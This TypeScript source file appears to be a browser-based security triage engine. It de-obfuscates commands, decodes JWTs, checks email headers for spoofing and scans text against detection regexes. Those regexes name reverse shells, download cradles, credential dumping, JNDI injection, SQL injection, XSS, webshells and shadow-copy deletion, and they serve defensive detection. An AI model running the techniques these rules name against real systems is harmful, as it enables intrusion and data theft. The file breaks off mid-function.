/**
 * BloodDog Deep Offline Text, Command, Log, Email-Header & Payload Analysis Engine
 * 100% Pure In-Browser TypeScript — ZERO external requests.
 */
import { gunzipSync, inflateSync, unzlibSync } from 'fflate';
import { extractIOCs, type ExtractedIOCs } from './irUtils';
import { runStaticSolverStep } from './deobfSolver';
import {
  bruteforceSingleByteXor,
  calcEntropy,
  computeMD5,
  computeSHA1,
  computeSHA256,
  detectScriptLanguage,
  runDeobfuscationPipeline,
  type DeobfuscationLayer,
  type XorCandidate,
} from './artifactAnalyzer';
import type { HostSeverity } from '../types/triage';

export const MAX_TEXT_ANALYSIS_CHARS = 2 * 1024 * 1024; // 2 MB browser-safe text limit

export interface TextFinding {
  id: string;
  severity: HostSeverity;
  category: string;
  mitre?: string;
  title: string;
  evidence: string;
}

export interface DecodedJwtInfo {
  raw: string;
  header: Record<string, any>;
  payload: Record<string, any>;
  algorithm: string;
  warnings: string[];
  issuedAt?: string;
  expiresAt?: string;
}

export interface ParsedEmailHeaderTrace {
  from?: string;
  replyTo?: string;
  returnPath?: string;
  to?: string;
  subject?: string;
  date?: string;
  spf?: string;
  dkim?: string;
  dmarc?: string;
  originatingIp?: string;
  spoofingWarnings: string[];
  hops: Array<{ index: number; fromHost: string; byHost: string; ip: string; raw: string }>;
}

export interface ExtendedIOCs extends ExtractedIOCs {
  emails: string[];
  cves: string[];
  registryKeys: string[];
  filePaths: string[];
  cryptoWallets: string[];
}

export interface TextAnalysisResult {
  id: string;
  label: string;
  analyzedAt: string;
  charCount: number;
  byteLength: number;
  lineCount: number;
  entropy: number;
  detectedKind: string;
  hashes: { md5: string; sha1: string; sha256: string };
  rawText: string;
  layers: DeobfuscationLayer[];
  finalText: string;
  riskScore: number;
  verdict: 'malicious' | 'suspicious' | 'caution' | 'clean';
  verdictLabel: string;
  findings: TextFinding[];
  iocs: ExtendedIOCs;
  jwts: DecodedJwtInfo[];
  emailHeaderTrace?: ParsedEmailHeaderTrace;
  formattedJson?: string;
}

/* ============================================================================
   1. Deep Multi-Layer Text De-obfuscation (adds CMD caret, PS vars/-join, HTML entities, rev)
   ============================================================================ */

function decodeHtmlEntities(s: string): string {
  return s
    .replace(/&#x([0-9a-fA-F]+);/g, (_, h) => String.fromCharCode(parseInt(h, 16)))
    .replace(/&#(\d+);/g, (_, d) => String.fromCharCode(parseInt(d, 10)))
    .replace(/&amp;/g, '&')
    .replace(/&lt;/g, '<')
    .replace(/&gt;/g, '>')
    .replace(/&quot;/g, '"')
    .replace(/&#39;|&apos;/g, "'");
}

function runExtendedDeobfuscation(rawInput: string): {
  layers: DeobfuscationLayer[];
  finalText: string;
} {
  const layers: DeobfuscationLayer[] = [];
  let current = rawInput.trim();
  if (!current) return { layers, finalText: '' };

  for (let round = 0; round < 12; round++) {
    let changed = false;

    // A. Windows CMD Caret ^ obfuscation (e.g. p^o^w^e^r^s^h^e^l^l / c^m^d / h^t^t^p)
    if (/(?:[A-Za-z]\^){3,}[A-Za-z]/.test(current)) {
      const cleaned = current.replace(/\^([A-Za-z0-9_.:/\\-])/g, '$1');
      if (cleaned !== current) {
        current = cleaned;
        layers.push({
          step: layers.length + 1,
          technique: 'Windows CMD 脱字符 (^) 去混淆',
          description: '移除插入在命令与路径中的 CMD 转义脱字符 (^)',
          output: current,
        });
        changed = true;
        continue;
      }
    }

    // B. HTML numeric/hex entities (&#x68;&#x74;... / &#104;...)
    if (/(&#x[0-9a-fA-F]{2,4};|&#\d{2,4};){4,}/.test(current)) {
      const dec = decodeHtmlEntities(current);
      if (dec !== current) {
        current = dec;
        layers.push({
          step: layers.length + 1,
          technique: 'HTML 实体编码还原',
          description: '解码 &#xXX; / &#DDD; 实体字符',
          output: current,
        });
        changed = true;
        continue;
      }
    }

    // C. PowerShell simple variable assignment inline resolution ($a='ht';$b='tp://';$a+$b)
    const varDefs = new Map<string, string>();
    const assignRe = /\$([A-Za-z_][A-Za-z0-9_]{0,20})\s*=\s*['"]([^'"]{1,120})['"]/g;
    let m: RegExpExecArray | null;
    while ((m = assignRe.exec(current)) !== null) {
      varDefs.set(m[1].toLowerCase(), m[2]);
    }
    if (varDefs.size >= 2) {
      // Substitute $var references outside assignments when used in expressions
      let substituted = current;
      let subCount = 0;
      for (const [k, v] of varDefs.entries()) {
        const useRe = new RegExp(`\\$${k}\\b(?!\\s*=)`, 'gi');
        if (useRe.test(substituted)) {
          substituted = substituted.replace(useRe, `'${v}'`);
          subCount++;
        }
      }
      if (subCount >= 2 && substituted !== current) {
        current = substituted;
        layers.push({
          step: layers.length + 1,
          technique: '脚本变量常量内联展开',
          description: `解析并内联替换了 ${subCount} 个拆分字符串变量`,
          output: current,
        });
        changed = true;
        continue;
      }
    }

    // C2. Static Expression Solver (Env-var indexing, .Replace chains, -split octal/hex/dec, arithmetic [char], XOR loops)
    const solved = runStaticSolverStep(current);
    if (solved && solved.output !== current) {
      current = solved.output;
      layers.push({
        step: layers.length + 1,
        technique: solved.technique,
        description: solved.description,
        output: current,
      });
      changed = true;
      continue;
    }

    // D. Core pipeline (PS backtick, Bash ANSI-C/IFS, -f format, concat, fromCharCode, -enc, Base64+Gzip/Deflate/Zlib, URL, Unicode, Hex)
    const core = runDeobfuscationPipeline(current);
    if (core.layers.length > 0 && core.finalText !== current) {
      for (const l of core.layers) {
        layers.push({
          step: layers.length + 1,
          technique: l.technique,
          description: l.description,
          output: l.output,
        });
      }
      current = core.finalText;
      changed = true;
      continue;
    }

    // E. Reversed string payload detection (e.g. `echo '...ptth' | rev` or standalone reversed URL/command)
    const revPipe = current.match(/echo\s+['"]([^'"]{12,})['"]\s*\|\s*rev/i);
    if (revPipe) {
      const reversed = revPipe[1].split('').reverse().join('');
      current = reversed;
      layers.push({
        step: layers.length + 1,
        technique: '字符串反转还原 (rev)',
        description: '还原经 rev 倒序混淆的命令字符串',
        output: current,
      });
      changed = true;
      continue;
    } else if (
      layers.length === 0 &&
      current.length >= 16 &&
      current.length <= 2000 &&
      !/(https?:\/\/|powershell|curl\s|bash\s)/i.test(current)
    ) {
      const reversed = current.split('').reverse().join('');
      if (/(https?:\/\/|powershell|Invoke-Expression|DownloadString|\/bin\/(?:ba)?sh|curl\s+)/i.test(reversed)) {
        current = reversed;
        layers.push({
          step: layers.length + 1,
          technique: '倒序字符串自动反转',
          description: '检测到整段载荷被倒序隐藏，已自动反转还原',
          output: current,
        });
        changed = true;
        continue;
      }
    }

    if (!changed) break;
  }

  return { layers, finalText: current };
}

/* ============================================================================
   2. Structured Recognizers: JWT, Email Header Trace, RFC2047 Decoder
   ============================================================================ */

export function decodeRfc2047(value: string): string {
  return value.replace(
    /=\?([^?]+)\?([BQ])\?([^?]+)\?=/gi,
    (full, charset: string, enc: string, payload: string) => {
      try {
        let bytes: Uint8Array;
        if (enc.toUpperCase() === 'B') {
          const bin = atob(payload);
          bytes = Uint8Array.from(bin, (c) => c.charCodeAt(0));
        } else {
          const qp = payload.replace(/_/g, ' ');
          const arr: number[] = [];
          for (let i = 0; i < qp.length; i++) {
            if (qp[i] === '=' && i + 2 < qp.length && /^[0-9a-fA-F]{2}$/.test(qp.slice(i + 1, i + 3))) {
              arr.push(parseInt(qp.slice(i + 1, i + 3), 16));
              i += 2;
            } else {
              arr.push(qp.charCodeAt(i));
            }
          }
          bytes = new Uint8Array(arr);
        }
        const cs = charset.toLowerCase().includes('gb') ? 'gb18030' : 'utf-8';
        return new TextDecoder(cs, { fatal: false }).decode(bytes);
      } catch {
        return full;
      }
    },
  );
}

function extractAndDecodeJwts(text: string): DecodedJwtInfo[] {
  const re = /(?:^|[\s"'=:(])(eyJ[A-Za-z0-9_-]{6,}\.eyJ[A-Za-z0-9_-]{6,}\.[A-Za-z0-9_-]*)(?=$|[\s"'<>,;)\]}])/g;
  const seen = new Set<string>();
  const out: DecodedJwtInfo[] = [];

  const b64UrlJson = (part: string): Record<string, any> | null => {
    try {
      const norm = part.replace(/-/g, '+').replace(/_/g, '/');
      const padded = norm + '='.repeat((4 - (norm.length % 4)) % 4);
      const str = new TextDecoder('utf-8').decode(
        Uint8Array.from(atob(padded), (c) => c.charCodeAt(0)),
      );
      return JSON.parse(str);
    } catch {
      return null;
    }
  };

  let m: RegExpExecArray | null;
  while ((m = re.exec(text)) !== null && out.length < 10) {
    const token = m[1];
    if (seen.has(token)) continue;
    seen.add(token);
    const [hPart, pPart, sigPart] = token.split('.');
    const header = b64UrlJson(hPart);
    const payload = b64UrlJson(pPart);
    if (!header || !payload) continue;

    const alg = String(header.alg || 'unknown');
    const warnings: string[] = [];
    if (alg.toLowerCase() === 'none' || !sigPart) {
      warnings.push('高危：JWT 签名算法为 none 或缺失签名部分（可能存在认证绕过风险）');
    }
    if (typeof payload.role === 'string' && /admin|root|super/i.test(payload.role)) {
      warnings.push(`包含高权限声明：role=${payload.role}`);
    }
    let issuedAt: string | undefined;
    let expiresAt: string | undefined;
    if (typeof payload.iat === 'number') {
      issuedAt = new Date(payload.iat * 1000).toISOString().replace('T', ' ').slice(0, 19) + ' UTC';
    }
    if (typeof payload.exp === 'number') {
      const expMs = payload.exp * 1000;
      expiresAt = new Date(expMs).toISOString().replace('T', ' ').slice(0, 19) + ' UTC';
      if (expMs < Date.now()) warnings.push('该 JWT 令牌已过期');
    }
    out.push({ raw: token, header, payload, algorithm: alg, warnings, issuedAt, expiresAt });
  }
  return out;
}

export function parseRawEmailHeaders(text: string): ParsedEmailHeaderTrace | undefined {
  // Require at least 2 standard email headers at start of lines
  const headerHits = (text.match(/^(?:From|To|Subject|Received|Return-Path|Authentication-Results|DKIM-Signature):/gim) || []).length;
  if (headerHits < 2) return undefined;

  // Unfold RFC 5322 folded headers (CRLF + whitespace)
  const headerBlock = text.split(/\r?\n\r?\n/)[0] || text;
  const unfolded = headerBlock.replace(/\r?\n[ \t]+/g, ' ');
  const lines = unfolded.split(/\r?\n/);

  const single = new Map<string, string>();
  const receivedLines: string[] = [];
  const authResults: string[] = [];

  for (const line of lines) {
    const idx = line.indexOf(':');
    if (idx <= 0) continue;
    const key = line.slice(0, idx).trim().toLowerCase();
    const val = decodeRfc2047(line.slice(idx + 1).trim());
    if (key === 'received') receivedLines.push(val);
    else if (key === 'authentication-results' || key === 'received-spf') authResults.push(val);
    else if (!single.has(key)) single.set(key, val);
  }

  const from = single.get('from');
  const replyTo = single.get('reply-to');
  const returnPath = single.get('return-path');
  const to = single.get('to');
  const subject = single.get('subject');
  const date = single.get('date');
  const originatingIp = single.get('x-originating-ip')?.replace(/[[\]]/g, '');

  const authAll = authResults.join(' ; ');
  const spf = authAll.match(/spf=(pass|fail|softfail|neutral|none|temperror|permerror)/i)?.[1]?.toUpperCase();
  const dkim = authAll.match(/dkim=(pass|fail|neutral|none|temperror|permerror)/i)?.[1]?.toUpperCase();
  const dmarc = authAll.match(/dmarc=(pass|fail|bestguesspass|none)/i)?.[1]?.toUpperCase();

  const extractDomain = (addr?: string): string | null => {
    if (!addr) return null;
    const m = addr.match(/@([A-Za-z0-9.-]+\.[A-Za-z]{2,})/);
    return m ? m[1].toLowerCase() : null;
  };
  const fromDom = extractDomain(from);
  const rpDom = extractDomain(returnPath);
  const rtDom = extractDomain(replyTo);

  const spoofingWarnings: string[] = [];
  if (fromDom && rpDom && fromDom !== rpDom && !rpDom.endsWith('.' + fromDom) && !fromDom.endsWith('.' + rpDom)) {
    spoofingWarnings.push(`发件人域名 (${fromDom}) 与实际退信路径 Return-Path (${rpDom}) 不一致，高度疑似仿冒发件人`);
  }
  if (fromDom && rtDom && fromDom !== rtDom) {
    spoofingWarnings.push(`Reply-To 回复域名 (${rtDom}) 与 From 域名 (${fromDom}) 不一致，可能用于诱导回复至攻击者邮箱`);
  }
  if (spf && (spf === 'FAIL' || spf === 'SOFTFAIL')) {
    spoofingWarnings.push(`SPF 校验未通过 (${spf})：发信源 IP 未获发件域授权`);
  }
  if (dkim && dkim === 'FAIL') {
    spoofingWarnings.push('DKIM 数字签名校验失败：邮件内容可能被篡改或伪造');
  }
  if (dmarc && dmarc === 'FAIL') {
    spoofingWarnings.push('DMARC 对齐校验失败：存在明确的域名仿冒风险');
  }
  // Wild phishing check 1: Mixed-Script Homoglyph Spoofing (Cyrillic / Greek mixed with Latin in From/Subject)
  const homoglyphCheck = `${from || ''} ${subject || ''}`;
  if (/[A-Za-z]/.test(homoglyphCheck) && /[\u0400-\u04FF\u0370-\u03FF]/.test(homoglyphCheck)) {
    spoofingWarnings.push('检测到发件人或主题混用西里尔/希腊同形异义字符 (Homoglyph Spoofing)，属于典型品牌钓鱼绕过手法');
  }
  // Wild phishing check 2: Malformed / TLD-less sender domain (e.g. user@promocoes701035750)
  if (from && /@[A-Za-z0-9-]+(?:\s|>|$)/.test(from) && !fromDom) {
    spoofingWarnings.push(`发件人邮箱域名格式异常或缺失顶级域 (TLD)：${from}`);
  }
  // Wild phishing check 3: High-value Financial/Crypto/Tech Brand Impersonation mismatch
  if (from) {
    const dispPart = from.replace(/<[^>]+>/g, '').trim();
    // Normalize common Cyrillic/Greek lookalikes before brand match
    const normDisp = dispPart
      .replace(/[аА]/g, 'a')
      .replace(/[еЕΕ]/g, 'e')
      .replace(/[оОΟ]/g, 'o')
      .replace(/[рРΡ]/g, 'p')
      .replace(/[сС]/g, 'c')
      .replace(/[тТΤ]/g, 't')
      .replace(/[мМΜ]/g, 'm')
      .replace(/[кКΚ]/g, 'k')
      .toLowerCase();
    const brands: Array<{ name: string; keywords: string[]; allowedDomains: string[] }> = [
      { name: 'MetaMask', keywords: ['metamask'], allowedDomains: ['metamask.io', 'consensys.net'] },
      { name: 'Ledger', keywords: ['ledger'], allowedDomains: ['ledger.com', 'ledger.fr'] },
      { name: 'OKX', keywords: ['okx'], allowedDomains: ['okx.com', 'okex.com'] },
      { name: 'Coinbase', keywords: ['coinbase'], allowedDomains: ['coinbase.com'] },
      { name: 'Binance', keywords: ['binance'], allowedDomains: ['binance.com'] },
      { name: 'PayPal', keywords: ['paypal'], allowedDomains: ['paypal.com', 'paypal.cn'] },
      { name: 'Visa', keywords: ['visa'], allowedDomains: ['visa.com', 'visa.com.br'] },
      { name: 'Bradesco', keywords: ['bradesco'], allowedDomains: ['bradesco.com.br', 'livelo.com.br'] },
      { name: 'Microsoft', keywords: ['microsoft'], allowedDomains: ['microsoft.com', 'office.com', 'live.com'] },
      { name: 'Apple', keywords: ['apple support', 'icloud', 'apple id'], allowedDomains: ['apple.com', 'icloud.com'] },
      { name: 'DocuSign', keywords: ['docusign'], allowedDomains: ['docusign.com', 'docusign.net'] },
    ];
    for (const b of brands) {
      if (b.keywords.some((kw) => normDisp.includes(kw))) {
        const domainOk =
          fromDom && b.allowedDomains.some((ad) => fromDom === ad || fromDom.endsWith('.' + ad));
        if (!domainOk) {
          spoofingWarnings.push(
            `品牌仿冒风险：发件人显示名冒充「${b.name}」，但实际发件域为 ${fromDom || '无效域名'}`,
          );
          break;
        }
      }
    }
  }
  // Wild phishing check 4: Completely unauthenticated email (SPF NONE/TEMPERROR + DKIM NONE)
  if ((spf === 'NONE' || spf === 'TEMPERROR') && dkim === 'NONE' && spoofingWarnings.length === 0) {
    spoofingWarnings.push(`发件域缺少有效身份认证（SPF=${spf} · DKIM=${dkim}），极易被攻击者伪造发件人`);
  }

  // Chronological hops (Received headers are newest-first -> reverse to origin-first)
  const hops = [...receivedLines].reverse().map((raw, idx) => {
    const fromHost = raw.match(/from\s+([^\s(]+)/i)?.[1] || '未知';
    const byHost = raw.match(/by\s+([^\s(;]+)/i)?.[1] || '未知';
    const ip =
      raw.match(/\[(\d{1,3}(?:\.\d{1,3}){3})\]/)?.[1] ||
      raw.match(/\b(\d{1,3}(?:\.\d{1,3}){3})\b/)?.[1] ||
      '—';
    return { index: idx + 1, fromHost, byHost, ip, raw };
  });

  return {
    from,
    replyTo,
    returnPath,
    to,
    subject,
    date,
    spf,
    dkim,
    dmarc,
    originatingIp,
    spoofingWarnings,
    hops,
  };
}

/* ============================================================================
   3. SecOps Text & Web/Log Threat Rules (25+ Rules)
   ============================================================================ */

const DEEP_TEXT_RULES: Array<{
  id: string;
  severity: HostSeverity;
  category: string;
  mitre: string;
  title: string;
  re: RegExp;
}> = [
  {
    id: 'TXT-01',
    severity: 'critical',
    category: '远程下载执行',
    mitre: 'T1105 / T1059',
    title: '检测到无文件远程拉取执行载荷 (Download Cradle)',
    re: /(DownloadString|DownloadData|IEX\s*\(|Invoke-Expression|curl\s+[^|\n]*\|\s*(?:ba)?sh|wget\s+[^|\n]*\|\s*(?:ba)?sh|certutil\s+.*-urlcache|bitsadmin\s+\/transfer|mshta\s+https?:)/i,
  },
  {
    id: 'TXT-02',
    severity: 'critical',
    category: '反弹 Shell / C2',
    mitre: 'T1059.004',
    title: '检测到交互式反弹 Shell 或原始 Socket 隧道指令',
    re: /(\/dev\/tcp\/|bash\s+-i\s+>&|nc\s+.*-e\s+\/bin|mkfifo\s+.*nc\s+|socat\s+.*exec:|Net\.Sockets\.TCPClient|pty\.spawn)/i,
  },
  {
    id: 'TXT-03',
    severity: 'critical',
    category: '凭证窃取',
    mitre: 'T1003',
    title: '检测到 LSASS / SAM / Shadow / Keychain 凭证窃取指令',
    re: /(mimikatz|sekurlsa|lsadump|comsvcs\.dll.*MiniDump|procdump.*lsass|reg\s+save\s+hklm\\(sam|system)|\/etc\/shadow|security\s+find-(?:generic|internet)-password|dump-keychain)/i,
  },
  {
    id: 'TXT-04',
    severity: 'critical',
    category: '漏洞利用 (JNDI/RCE)',
    mitre: 'T1190',
    title: '检测到 Log4Shell / JNDI 注入或表达式远程代码执行载荷',
    re: /(\$\{jndi:(?:ldap|ldaps|rmi|dns|iiop):|\$\{lower:|\{\{\s*7\s*\*\s*7\s*\}\}|Runtime\.getRuntime\(\)\.exec|ProcessBuilder|ognl\.OgnlContext)/i,
  },
  {
    id: 'TXT-05',
    severity: 'critical',
    category: '勒索/破坏恢复',
    mitre: 'T1490',
    title: '检测到删除卷影副本或破坏系统恢复机制指令',
    re: /(vssadmin\s+delete\s+shadows|wmic\s+shadowcopy\s+delete|bcdedit\s+.*recoveryenabled\s+no|wbadmin\s+delete\s+catalog)/i,
  },
  {
    id: 'TXT-06',
    severity: 'high',
    category: 'Web 攻击 (SQL 注入)',
    mitre: 'T1190',
    title: '检测到 SQL 注入攻击载荷 (UNION / 盲注 / 堆叠执行)',
    re: /(UNION\s+(?:ALL\s+)?SELECT\b|WAITFOR\s+DELAY\s+['"]|BENCHMARK\s*\(\d+|SLEEP\s*\(\d+\)|xp_cmdshell|INTO\s+OUTFILE|OR\s+['"]?1['"]?\s*=\s*['"]?1)/i,
  },
  {
    id: 'TXT-07',
    severity: 'high',
    category: 'Web 攻击 (目录穿越/LFI)',
    mitre: 'T1190',
    title: '检测到目录穿越或敏感文件读取特征',
    re: /((\.\.[\\/]){3,}(?:etc[\\/]passwd|windows[\\/]win\.ini|boot\.ini)|php:\/\/(?:filter|input)|file:\/\/\/etc\/passwd)/i,
  },
  {
    id: 'TXT-08',
    severity: 'high',
    category: 'Web 攻击 (XSS / 脚本注入)',
    mitre: 'T1059.007',
    title: '检测到跨站脚本注入 (XSS) 或事件劫持载荷',
    re: /(<script\b[^>]*>.*?(?:alert|document\.cookie|fetch|eval)|onerror\s*=\s*['"]?(?:alert|eval|fetch)|javascript:\s*(?:alert|eval))/i,
  },
  {
    id: 'TXT-09',
    severity: 'high',
    category: '防御规避',
    mitre: 'T1562.001',
    title: '检测到绕过 AMSI / 禁用安全软件 / 清除日志特征',
    re: /(AmsiUtils|amsiInitFailed|Set-MpPreference\s+.*Disable|Add-MpPreference\s+-Exclusion|wevtutil\s+cl|Clear-EventLog|history\s+-c|xattr\s+-d\s+com\.apple\.quarantine)/i,
  },
  {
    id: 'TXT-10',
    severity: 'high',
    category: '持久化驻留',
    mitre: 'T1547 / T1053',
    title: '检测到持久化自启动配置（计划任务/注册表/Cron/LaunchAgent）',
    re: /(schtasks\s+\/create|CurrentVersion\\Run|New-ScheduledTask|crontab|\/etc\/cron|LaunchAgents|LaunchDaemons|authorized_keys|ld\.so\.preload|systemctl\s+enable)/i,
  },
  {
    id: 'TXT-11',
    severity: 'high',
    category: 'Webshell 后门',
    mitre: 'T1505.003',
    title: '检测到 Webshell 一句话木马或动态代码求值特征',
    re: /(eval\s*\(\s*(?:base64_decode|gzinflate|\$_(?:POST|GET|REQUEST))|assert\s*\(\s*\$_|shell_exec\s*\(|passthru\s*\(|<%@\s*Page\s+Language|Runtime\.getRuntime)/i,
  },
  {
    id: 'TXT-11B',
    severity: 'critical',
    category: '公式 / DDE 命令注入',
    mitre: 'T1559.002',
    title: '检测到 CSV / 电子表格公式 DDE 命令执行注入特征',
    re: /(?:^|[\s,"'=])(?:=|\+|@|-)\s*(?:cmd|powershell|mshta|msexcel|ddeauto)\s*\||ss:Formula=["'][^"']*(?:cmd|powershell|mshta)\s*\|/i,
  },
  {
    id: 'TXT-12',
    severity: 'medium',
    category: '云密钥 / 敏感凭据泄露',
    mitre: 'T1552',
    title: '文本中疑似包含明文云 AccessKey / 私钥 / API Token',
    re: /(AKIA[0-9A-Z]{16}|LTAI[A-Za-z0-9]{16,24}|-----BEGIN\s+(?:RSA\s+|EC\s+|OPENSSH\s+)?PRIVATE\s+KEY-----|ghp_[A-Za-z0-9]{36}|sk-[A-Za-z0-9]{32,})/,
  },
  {
    id: 'TXT-13',
    severity: 'medium',
    category: '挖矿程序特征',
    mitre: 'T1496',
    title: '检测到加密矿池协议或挖矿参数',
    re: /(stratum\+tcp:\/\/|stratum\+ssl:\/\/|xmrig|monero|--donate-level|cryptonight)/i,
  },
];

export function extractExtendedIOCs(text: string): ExtendedIOCs {
  const base = extractIOCs(text);
  const emails = Array.from(
    new Set(text.match(/\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}\b/g) || []),
  ).slice(0, 60);
  const cves = Array.from(new Set((text.match(/\bCVE-\d{4}-\d{4,7}\b/gi) || []).map((c) => c.toUpperCase()))).slice(0, 40);
  const registryKeys = Array.from(
    new Set(
      text.match(/\b(?:HKEY_[A-Z_]+|HKLM|HKCU|HKCR|HKU)\\[^\s"'<>|;,]+/gi) || [],
    ),
  ).slice(0, 50);
  const filePaths = Array.from(
    new Set(
      text.match(/(?:[A-Za-z]:\\[^\s"'<>|;,\r\n]{3,}|\/(?:etc|tmp|var|dev\/shm|usr|opt|root|home|Users|Library)\/[^\s"'<>|;,\r\n]{2,})/g) ||
        [],
    ),
  ).slice(0, 60);
  const cryptoWallets = Array.from(
    new Set(
      text.match(/\b(?:(?:bc1|[13])[a-zA-HJ-NP-Z0-9]{25,39}|0x[a-fA-F0-9]{40}|4[0-9AB][1-9A-HJ-NP-Za-km-z]{93})\b/g) ||
        [],
    ),
  ).slice(0, 30);

  return { ...base, emails, cves, registryKeys, filePaths, cryptoWallets };
}

/* ============================================================================
   4. Interactive Manual CyberChef-Style Single-Step Transforms
   ============================================================================ */

export type ManualTransformOp =
  | 'b64_utf8'
  | 'b64_utf16le'
  | 'b64_gzip'
  | 'b64_deflate'
  | 'b64_zlib'
  | 'url_decode'
  | 'hex_decode'
  | 'html_decode'
  | 'unicode_unescape'
  | 'rot13'
  | 'reverse'
  | 'pretty_json';

export function applyManualTransform(input: string, op: ManualTransformOp): { ok: boolean; output: string; error?: string } {
  const s = input.trim();
  if (!s) return { ok: false, output: '', error: '输入内容为空' };

  const b64Bytes = (raw: string) => {
    const clean = raw.replace(/\s+/g, '').replace(/-/g, '+').replace(/_/g, '/');
    const pad = clean + '='.repeat((4 - (clean.length % 4)) % 4);
    const bin = atob(pad);
    return Uint8Array.from(bin, (c) => c.charCodeAt(0));
  };

  try {
    switch (op) {
      case 'b64_utf8':
        return { ok: true, output: new TextDecoder('utf-8').decode(b64Bytes(s)) };
      case 'b64_utf16le': {
        const b = b64Bytes(s);
        let out = '';
        for (let i = 0; i + 1 < b.length; i += 2) out += String.fromCharCode(b[i] | (b[i + 1] << 8));
        return { ok: true, output: out };
      }
      case 'b64_gzip':
        return { ok: true, output: new TextDecoder('utf-8').decode(gunzipSync(b64Bytes(s))) };
      case 'b64_deflate':
        return { ok: true, output: new TextDecoder('utf-8').decode(inflateSync(b64Bytes(s))) };
      case 'b64_zlib':
        return { ok: true, output: new TextDecoder('utf-8').decode(unzlibSync(b64Bytes(s))) };
      case 'url_decode':
        return { ok: true, output: decodeURIComponent(s.replace(/\+/g, ' ')) };
      case 'hex_decode': {
        const clean = s.replace(/(?:0x|\\x|[\s,:;-])+/gi, '');
        if (clean.length % 2 !== 0 || !/^[0-9a-fA-F]+$/.test(clean)) {
          return { ok: false, output: '', error: '不是合法的偶数长度 Hex 字符串' };
        }
        const bytes = new Uint8Array(clean.length / 2);
        for (let i = 0; i < bytes.length; i++) bytes[i] = parseInt(clean.slice(i * 2, i * 2 + 2), 16);
        return { ok: true, output: new TextDecoder('utf-8').decode(bytes) };
      }
      case 'html_decode':
        return { ok: true, output: decodeHtmlEntities(s) };
      case 'unicode_unescape':
        return {
          ok: true,
          output: s
            .replace(/\\u([0-9a-fA-F]{4})/g, (_, h) => String.fromCharCode(parseInt(h, 16)))
            .replace(/\\x([0-9a-fA-F]{2})/g, (_, h) => String.fromCharCode(parseInt(h, 16))),
        };
      case 'rot13':
        return {
          ok: true,
          output: s.replace(/[A-Za-z]/g, (c) => {
            const base = c <= 'Z' ? 65 : 97;
            return String.fromCharCode(((c.charCodeAt(0) - base + 13) % 26) + base);
          }),
        };
      case 'reverse':
        return { ok: true, output: s.split('').reverse().join('') };
      case 'pretty_json':
        return { ok: true, output: JSON.stringify(JSON.parse(s), null, 2) };
      default:
        return { ok: false, output: '', error: '未知转换操作' };
    }
  } catch (err) {
    return { ok: false, output: '', error: err instanceof Error ? err.message : '解码失败，请确认输入格式' };
  }
}

export function xorBruteforceText(input: string): XorCandidate[] {
  const s = input.trim().slice(0, 32768);
  const hexClean = s.replace(/(?:0x|\\x|[\s,:;-])+/gi, '');
  if (hexClean.length >= 12 && hexClean.length % 2 === 0 && /^[0-9a-fA-F]+$/.test(hexClean)) {
    const bytes = new Uint8Array(hexClean.length / 2);
    for (let i = 0; i < bytes.length; i++) bytes[i] = parseInt(hexClean.slice(i * 2, i * 2 + 2), 16);
    return bruteforceSingleByteXor(bytes, 8);
  }
  return bruteforceSingleByteXor(new TextEncoder().encode(s), 8);
}

/* ============================================================================
   5. Master Text Analysis Entry Point + Built-in SecOps Demo Samples
   ============================================================================ */

export function analyzeTextDeep(rawText: string, label = '文本/命令研判'): TextAnalysisResult {
  const safeRaw = rawText.length > MAX_TEXT_ANALYSIS_CHARS ? rawText.slice(0, MAX_TEXT_ANALYSIS_CHARS) : rawText;
  const bytes = new TextEncoder().encode(safeRaw);
  const hashes = {
    md5: computeMD5(bytes),
    sha1: computeSHA1(bytes),
    sha256: computeSHA256(bytes),
  };
  const entropy = calcEntropy(bytes, 0, Math.min(bytes.length, 512 * 1024));
  const deobf = runExtendedDeobfuscation(safeRaw.slice(0, 512 * 1024));
  // Scan the ENTIRE safeRaw (up to 2 MB) + deobfuscated text so attacks at the end of large logs are NEVER missed!
  const corpus = deobf.finalText && deobf.finalText !== safeRaw.slice(0, 512 * 1024)
    ? `${safeRaw}\n${deobf.finalText}`
    : safeRaw;

  const findings: TextFinding[] = [];
  if (deobf.layers.length > 0) {
    findings.push({
      id: 'txt_obf',
      severity: deobf.layers.length >= 2 ? 'high' : 'medium',
      category: '多层混淆还原',
      mitre: 'T1027',
      title: `自动剥离 ${deobf.layers.length} 层编码/混淆保护`,
      evidence: deobf.layers.map((l) => `${l.step}. ${l.technique}`).join(' → '),
    });
  }

  for (const rule of DEEP_TEXT_RULES) {
    const m = corpus.match(rule.re);
    if (m) {
      const idx = m.index ?? 0;
      const snippet = corpus
        .slice(Math.max(0, idx - 40), Math.min(corpus.length, idx + 150))
        .replace(/[\r\n]+/g, ' ')
        .trim();
      findings.push({
        id: rule.id,
        severity: rule.severity,
        category: rule.category,
        mitre: rule.mitre,
        title: rule.title,
        evidence: snippet,
      });
    }
  }

  const jwts = extractAndDecodeJwts(corpus);
  for (const jwt of jwts) {
    if (jwt.warnings.length > 0) {
      findings.push({
        id: `jwt_warn_${jwt.algorithm}`,
        severity: jwt.algorithm.toLowerCase() === 'none' ? 'critical' : 'medium',
        category: 'JWT 令牌审计',
        mitre: 'T1528',
        title: `JWT 令牌存在异常 (${jwt.algorithm})`,
        evidence: jwt.warnings.join('；'),
      });
    }
  }

  const emailHeaderTrace = parseRawEmailHeaders(rawText);
  if (emailHeaderTrace && emailHeaderTrace.spoofingWarnings.length > 0) {
    findings.push({
      id: 'eml_hdr_spoof',
      severity: 'critical',
      category: '邮件头伪造',
      mitre: 'T1566',
      title: `邮件头存在发件人伪造 / SPF-DKIM-DMARC 异常 (${emailHeaderTrace.spoofingWarnings.length} 项)`,
      evidence: emailHeaderTrace.spoofingWarnings.join('；'),
    });
  }

  let formattedJson: string | undefined;
  if (/^\s*[\[{]/.test(rawText.trim())) {
    try {
      formattedJson = JSON.stringify(JSON.parse(rawText.trim()), null, 2);
    } catch {
      // not pure JSON
    }
  }

  const iocs = extractExtendedIOCs(corpus);
  if (iocs.publicIps.length > 0 || iocs.urls.length > 0) {
    findings.push({
      id: 'txt_iocs',
      severity: 'medium',
      category: '网络 IOC',
      mitre: 'T1071',
      title: `提取到 ${iocs.publicIps.length} 个公网 IP、${iocs.urls.length} 个 URL、${iocs.domains.length} 个域名`,
      evidence: [...iocs.urls.slice(0, 3), ...iocs.publicIps.slice(0, 5)].join(', '),
    });
  }

  const rank: Record<HostSeverity, number> = { critical: 0, high: 1, medium: 2, low: 3 };
